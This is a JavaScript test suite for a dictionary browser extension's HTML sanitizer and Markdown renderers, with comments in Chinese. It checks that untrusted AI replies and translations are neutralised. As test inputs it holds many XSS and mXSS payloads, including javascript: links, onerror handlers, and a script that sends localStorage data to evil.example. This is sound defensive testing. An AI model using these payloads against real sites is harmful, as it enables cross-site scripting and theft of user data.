// node --test test/html-sanitizer.test.mjs
// R14：AI 回覆（marked 輸出）與第三方譯文都是不可信輸入，放進頁面前必須淨化。
// 這裡驗證白名單淨化器本身、內容腳本的 Markdown 渲染器，以及三個落點的接線。
import assert from 'node:assert/strict';
import { test, describe } from 'node:test';
import { readFileSync } from 'node:fs';
import { JSDOM } from 'jsdom';
import { sanitizeHtml, sanitizeHtmlToFragment, safeHttpsUrl, ALLOWED_TAGS } from '../src/shared/html-sanitizer.js';
import { renderMarkdown } from '../src/content/markdown.js';

const read = (f) => readFileSync(new URL('../' + f, import.meta.url), 'utf8');

function makeDoc() {
  return new JSDOM('<!doctype html><body></body>', { url: 'https://ext.local/wordbook.html' }).window.document;
}

/** 淨化後掛進真實 DOM 再檢查，等同頁面實際拿到的結果。 */
function clean(html) {
  const doc = makeDoc();
  const host = doc.createElement('div');
  host.appendChild(sanitizeHtmlToFragment(html, doc));
  doc.body.appendChild(host);
  return host;
}

/** 任何元素都不得帶事件處理器、style、src 等屬性；只允許白名單屬性。 */
function assertOnlySafeMarkup(host) {
  const allowedAttrs = { a: ['href', 'target', 'rel'], th: ['align'], td: ['align'], ol: ['start'] };
  for (const el of host.querySelectorAll('*')) {
    const tag = el.localName;
    assert.ok(ALLOWED_TAGS.includes(tag), `unexpected <${tag}>`);
    for (const attr of el.getAttributeNames()) {
      assert.ok((allowedAttrs[tag] || []).includes(attr), `unexpected ${attr} on <${tag}>`);
    }
    if (tag === 'a' && el.hasAttribute('href')) assert.match(el.getAttribute('href'), /^https:\/\//);
  }
}

describe('sanitizeHtml：攻擊向量', () => {
  test('<script> 連同內容整個移除', () => {
    const host = clean('<p>hi</p><script>window.pwned = 1</script><p>there</p>');
    assert.equal(host.querySelector('script'), null);
    assert.equal(host.textContent, 'hithere');
    assert.doesNotMatch(host.innerHTML, /pwned/);
    assertOnlySafeMarkup(host);
  });

  test('<img src=x onerror=...> 移除，不留事件處理器', () => {
    const host = clean('<p>a<img src=x onerror="alert(1)">b</p>');
    assert.equal(host.querySelector('img'), null);
    assert.doesNotMatch(host.innerHTML, /onerror|alert/i);
    assert.equal(host.textContent, 'ab');
    assertOnlySafeMarkup(host);
  });

  test('<img src="https://tracker/pixel"> 追蹤像素移除（不發出任何請求）', () => {
    const host = clean('<p>hello <img src="https://tracker/pixel" width="1" height="1"></p>');
    assert.equal(host.querySelector('img'), null);
    assert.doesNotMatch(host.innerHTML, /tracker|src=/i);
    assertOnlySafeMarkup(host);
  });

  test('javascript: 連結去掉 href，保留文字', () => {
    for (const href of ['javascript:alert(1)', ' JaVaScRiPt:alert(1)', 'java\tscript:alert(1)', '&#106;avascript:alert(1)', 'data:text/html,<script>1</script>', 'vbscript:x', 'http://example.com/', '//example.com/', '/relative', 'https://jyut.hk@evil.example/']) {
      const host = clean(`<a href="${href}">click</a>`);
      const a = host.querySelector('a');
      assert.ok(a, href);
      assert.equal(a.hasAttribute('href'), false, href);
      assert.equal(a.textContent, 'click');
      assertOnlySafeMarkup(host);
    }
  });

  test('https: 連結保留，並強制 target 與 rel', () => {
    const a = clean('<a href="https://jyut.hk/word/1?a=1&b=2" onclick="x()" target="_top" rel="opener" style="color:red">JYUT</a>').querySelector('a');
    assert.equal(a.getAttribute('href'), 'https://jyut.hk/word/1?a=1&b=2');
    assert.equal(a.getAttribute('target'), '_blank');
    assert.equal(a.getAttribute('rel'), 'noopener noreferrer nofollow');
    assert.deepEqual(a.getAttributeNames().sort(), ['href', 'rel', 'target']);
  });

  test('事件處理器、style、class、id、data-* 屬性一律不保留', () => {
    const host = clean('<p onclick="x()" onmouseover="y()" style="background:url(https://tracker/p)" class="c" id="i" data-x="1">t</p><span style="position:fixed;inset:0">s</span>');
    assertOnlySafeMarkup(host);
    assert.equal(host.querySelector('p').getAttributeNames().length, 0);
    assert.equal(host.querySelector('span').getAttributeNames().length, 0);
  });

  test('style、iframe、object、embed、form、svg、math、template 等整個丟棄', () => {
    const host = clean([
      '<style>p{background:url(https://tracker/css)}</style>',
      '<iframe src="https://evil.example/"></iframe>',
      '<object data="https://evil.example/x"></object><embed src="https://evil.example/y">',
      '<form action="https://evil.example/"><input name="pw"><button>go</button></form>',
      '<svg><script>alert(1)</script><a xlink:href="javascript:alert(1)"><text>x</text></a></svg>',
      '<math><mi xlink:href="javascript:alert(1)">m</mi></math>',
      '<template><img src=x onerror=alert(1)></template>',
      '<video src="https://evil.example/v" autoplay></video><audio src="https://evil.example/a"></audio>',
      '<link rel="stylesheet" href="https://evil.example/c.css"><meta http-equiv="refresh" content="0;url=https://evil.example/">',
      '<base href="https://evil.example/">',
      '<p>kept</p>',
    ].join(''));
    assert.equal(host.textContent, 'kept');
    assert.equal(host.children.length, 1);
    assertOnlySafeMarkup(host);
  });

  test('常見 mXSS / 解析混淆寫法不會產生可執行標記', () => {
    for (const payload of [
      '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>',
      '<svg><style><img src=x onerror=alert(1)></style></svg>',
      '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=x onerror=alert(1)&gt;">',
      '<p><!-- <img src=x onerror=alert(1)> --></p>',
      '<scr<script>ipt>alert(1)</scr</script>ipt>',
      '<div><img src=x onerror=alert(1)//',
      '<a href="https://ok.example/" onfocus=alert(1) autofocus>x</a>',
      '<details open ontoggle=alert(1)>x</details>',
      '<body onload=alert(1)><p>x</p>',
    ]) {
      const host = clean(payload);
      assertOnlySafeMarkup(host);
      // 重新序列化再解析一次，結果仍然安全（沒有第二次解析才出現的標記）
      const again = clean(host.innerHTML);
      assertOnlySafeMarkup(again);
      assert.equal(again.innerHTML, host.innerHTML, payload);
      assert.doesNotMatch(host.innerHTML, /<(script|img|svg|style|iframe)\b/i, payload);
      assert.doesNotMatch(host.innerHTML, /\son\w+\s*=/i, payload);
    }
  });

  test('未知標籤只拆外殼、保留文字；註解移除', () => {
    const host = clean('<div><font color="red">紅</font><marquee>字</marquee><!-- c --><custom-el>x</custom-el></div>');
    assert.equal(host.innerHTML, '紅字x');
  });

  test('巢狀過深時停止深入，不會爆棧', () => {
    const host = clean('<span>'.repeat(5000) + 'deep' + '</span>'.repeat(5000));
    assertOnlySafeMarkup(host);
    assert.ok(host.querySelectorAll('span').length <= 64);
  });

  test('非字串輸入與空值', () => {
    const doc = makeDoc();
    assert.equal(sanitizeHtml(null, doc), '');
    assert.equal(sanitizeHtml(undefined, doc), '');
    assert.equal(sanitizeHtml(42, doc), '42');
    assert.throws(() => sanitizeHtml('<p>x</p>', {}), TypeError);
  });
});

describe('sanitizeHtml：保留正常排版', () => {
  test('白名單格式標籤原樣保留', () => {
    const html = '<h1>a</h1><h2>b</h2><h3>c</h3><h4>d</h4><p>p <strong>s</strong> <em>e</em> <code>c</code><br>n</p><pre><code>x &lt; y</code></pre><ul><li>u</li></ul><ol start="3"><li>o</li></ol><blockquote><p>q</p></blockquote><hr><span>sp</span>';
    assert.equal(sanitizeHtml(html, makeDoc()), html);
  });

  test('表格與對齊保留，其餘屬性去掉', () => {
    const out = sanitizeHtml('<table class="t"><thead><tr><th align="center" onclick="x()">h</th></tr></thead><tbody><tr><td align="javascript:1" style="x">d</td></tr></tbody></table>', makeDoc());
    assert.equal(out, '<table><thead><tr><th align="center">h</th></tr></thead><tbody><tr><td>d</td></tr></tbody></table>');
  });

  test('文字中的特殊字元在序列化時保持轉義', () => {
    assert.equal(sanitizeHtml('<p>1 &lt; 2 &amp; &lt;script&gt;</p>', makeDoc()), '<p>1 &lt; 2 &amp; &lt;script&gt;</p>');
  });
});

describe('safeHttpsUrl', () => {
  test('只放行絕對 https: 網址', () => {
    assert.equal(safeHttpsUrl('https://jyut.hk/a'), 'https://jyut.hk/a');
    assert.equal(safeHttpsUrl('  HTTPS://Jyut.HK/a  '), 'https://jyut.hk/a');
    for (const bad of [null, undefined, 1, '', 'http://jyut.hk/', 'javascript:alert(1)', 'data:text/html,x', '//jyut.hk/', 'jyut.hk', 'https:/jyut.hk', 'https://', 'https://user:pw@jyut.hk/', 'chrome-extension://abc/x.html', 'file:///etc/passwd']) {
      assert.equal(safeHttpsUrl(bad), null, String(bad));
    }
  });
});

describe('marked 輸出經淨化後才進入生詞本頁面', () => {
  // 用擴展實際載入的 marked.min.js，確認「惡意 AI 回覆 → marked → 淨化器」整條鏈
  const dom = new JSDOM('<!doctype html><body></body>', { url: 'https://ext.local/wordbook.html', runScripts: 'outside-only' });
  dom.window.eval(read('marked.min.js'));
  const { marked } = dom.window;

  const render = (md) => {
    const host = dom.window.document.createElement('div');
    host.appendChild(sanitizeHtmlToFragment(marked.parse(md), dom.window.document));
    return host;
  };

  test('marked 本身不淨化：未經淨化的輸出確實含有攻擊標記（所以淨化器不可省）', () => {
    const raw = marked.parse('hi <img src=x onerror=alert(1)>\n\n[x](javascript:alert(1))');
    assert.match(raw, /onerror/);
    assert.match(raw, /javascript:/);
  });

  test('惡意回覆全部被中和，正常 Markdown 排版保留', () => {
    const host = render([
      '# 標題',
      '',
      '**粗** 同 *斜*，仲有 `code`。',
      '',
      '- 一',
      '- 二',
      '',
      '> 引用',
      '',
      '| 字 | 音 |',
      '| :-: | - |',
      '| 我 | ngo5 |',
      '',
      '<script>fetch("https://evil.example/?k=" + localStorage.key)</script>',
      '',
      '<img src=x onerror="alert(1)">',
      '',
      '<img src="https://tracker/pixel">',
      '',
      '![pixel](https://tracker/pixel)',
      '',
      '[click](javascript:alert(1)) [ok](https://jyut.hk/)',
      '',
      '<a href="javascript:alert(1)">raw link</a>',
    ].join('\n'));

    assertOnlySafeMarkup(host);
    for (const sel of ['script', 'img', 'iframe', 'style']) assert.equal(host.querySelector(sel), null, sel);
    assert.doesNotMatch(host.innerHTML, /javascript:|onerror|tracker|evil\.example/i);

    assert.equal(host.querySelector('h1').textContent, '標題');
    assert.equal(host.querySelector('strong').textContent, '粗');
    assert.equal(host.querySelector('em').textContent, '斜');
    assert.equal(host.querySelector('code').textContent, 'code');
    assert.equal(host.querySelectorAll('li').length, 2);
    assert.ok(host.querySelector('blockquote'));
    assert.equal(host.querySelector('th').getAttribute('align'), 'center');
    const links = [...host.querySelectorAll('a')];
    assert.deepEqual(links.map((a) => a.getAttribute('href')), [null, 'https://jyut.hk/', null]);
    assert.deepEqual(links.map((a) => a.textContent), ['click', 'ok', 'raw link']);
  });
});

describe('內容腳本的 Markdown 渲染器（網頁內彈窗）', () => {
  const render = (md) => {
    const doc = makeDoc();
    const host = doc.createElement('div');
    host.innerHTML = renderMarkdown(md);
    return host;
  };

  test('內嵌 HTML 一律轉義成文字', () => {
    const host = render('<script>alert(1)</script> <img src=x onerror=alert(1)> <img src="https://tracker/pixel">');
    assert.equal(host.querySelector('script'), null);
    assert.equal(host.querySelector('img'), null);
    assert.match(host.textContent, /<script>alert\(1\)<\/script>/);
  });

  test('javascript: 等非 https 連結只顯示文字', () => {
    // 渲染器的連結語法在第一個「)」結束，所以網址本身不含括號
    for (const target of ['javascript:void 0', 'javascript:location=name', 'data:text/html,x', 'http://example.com/', '/relative']) {
      const host = render(`[click](${target})`);
      assert.equal(host.querySelector('a'), null, target);
      assert.equal(host.textContent, 'click');
    }
    assert.equal(render('[click](javascript:alert(1))').querySelector('a'), null);
  });

  test('連結網址無法跳出 href 屬性注入事件處理器', () => {
    for (const md of ['[x](" onmouseover="alert(1))', "[x](https://a.example/\" onmouseover=\"alert(1))", "[x](https://a.example/' onclick='alert(1))", '[x" onmouseover="alert(1)](https://a.example/)']) {
      const host = render(md);
      for (const el of host.querySelectorAll('*')) {
        for (const attr of el.getAttributeNames()) assert.doesNotMatch(attr, /^on/i, md);
      }
    }
  });

  test('https 連結保留並加上 rel', () => {
    const a = render('[JYUT](https://jyut.hk/w?a=1&b=2)').querySelector('a');
    assert.equal(a.getAttribute('href'), 'https://jyut.hk/w?a=1&b=2');
    assert.equal(a.getAttribute('target'), '_blank');
    assert.equal(a.getAttribute('rel'), 'noopener noreferrer nofollow');
  });
});

describe('接線：三個不可信 HTML 落點', () => {
  test('html-sanitizer.js 由 build.mjs 打包成全域 JyutHtmlSanitizer，列入打包清單，並在 wordbook.js 之前載入', () => {
    assert.match(read('build.mjs'), /in: 'src\/shared\/html-sanitizer\.js', out: 'html-sanitizer\.js', globalName: 'JyutHtmlSanitizer'/);
    assert.match(read('scripts/package.sh'), /html-sanitizer\.js \\/);
    const html = read('wordbook.html');
    const i = html.indexOf('<script src="html-sanitizer.js"></script>');
    assert.ok(i > 0 && html.indexOf('src="wordbook.js"') > i);
  });

  test('打包後的 html-sanitizer.js 暴露 sanitizeHtmlToFragment，行為與原始碼一致', () => {
    const dom = new JSDOM('<!doctype html><body></body>', { url: 'https://ext.local/wordbook.html', runScripts: 'outside-only' });
    dom.window.eval(read('html-sanitizer.js') + '\n;window.JyutHtmlSanitizer = JyutHtmlSanitizer;');
    const api = dom.window.JyutHtmlSanitizer;
    assert.equal(typeof api.sanitizeHtmlToFragment, 'function');
    assert.equal(api.sanitizeHtml('<p onclick="x()">a<img src=x onerror=alert(1)></p><script>1</script>', dom.window.document), '<p>a</p>');
  });

  test('wordbook.js：marked 輸出只經 renderMarkdownInto() 淨化後進入頁面，失敗時退回純文字', () => {
    const src = read('wordbook.js');
    // marked.parse 只在回傳未淨化 HTML 的 renderMarkdownUnsafe 內出現
    const start = src.indexOf('function renderMarkdownUnsafe(text)');
    const end = src.indexOf('function renderMarkdownInto(el, text)');
    assert.ok(start > 0 && end > start);
    assert.equal(src.split('marked.parse(').length - 1, 1);
    assert.ok(src.indexOf('marked.parse(') > start && src.indexOf('marked.parse(') < end);
    // renderMarkdownUnsafe 只有 renderMarkdownInto 一個調用者，而且結果直接交給淨化器
    assert.equal(src.split('renderMarkdownUnsafe(').length - 1, 2);
    assert.match(src, /el\.replaceChildren\(sanitizer\.sanitizeHtmlToFragment\(renderMarkdownUnsafe\(text\), document\)\);/);
    const into = src.slice(end, src.indexOf('const WORDBOOK_KEY', end));
    assert.match(into, /catch \(e\) \{\s*el\.textContent = text \|\| '';/);
    // AI 回覆不再拼進 innerHTML 模板
    assert.doesNotMatch(src, /\$\{renderMarkdown\w*\(/);
    assert.match(src, /renderMarkdownInto\(bubble\.querySelector\('\.ai-response-content'\), replyText\);/);
  });

  test('wordbook.js 與內容腳本：譯文以 textContent 放入，不拼進 innerHTML', () => {
    for (const file of ['wordbook.js', 'src/content/index.js']) {
      const src = read(file);
      assert.doesNotMatch(src, /innerHTML = `[^`]*\$\{(translation|cached)\}/, file);
      assert.match(src, /transEl\.lastElementChild\.textContent = value;/, file);
      assert.match(src, /setTranslationText\(translation\);/, file);
      assert.match(src, /setTranslationText\(cached\);/, file);
    }
  });

  test('內容腳本：問答錯誤訊息先轉義', () => {
    const src = read('src/content/index.js');
    assert.doesNotMatch(src, /\$\{response \? response\.error/);
    assert.doesNotMatch(src, /\$\{chrome\.runtime\.lastError\.message\}/);
    assert.match(src, /\$\{escapeHtml\(response \? response\.error : '未知錯誤'\)\}/);
  });
});
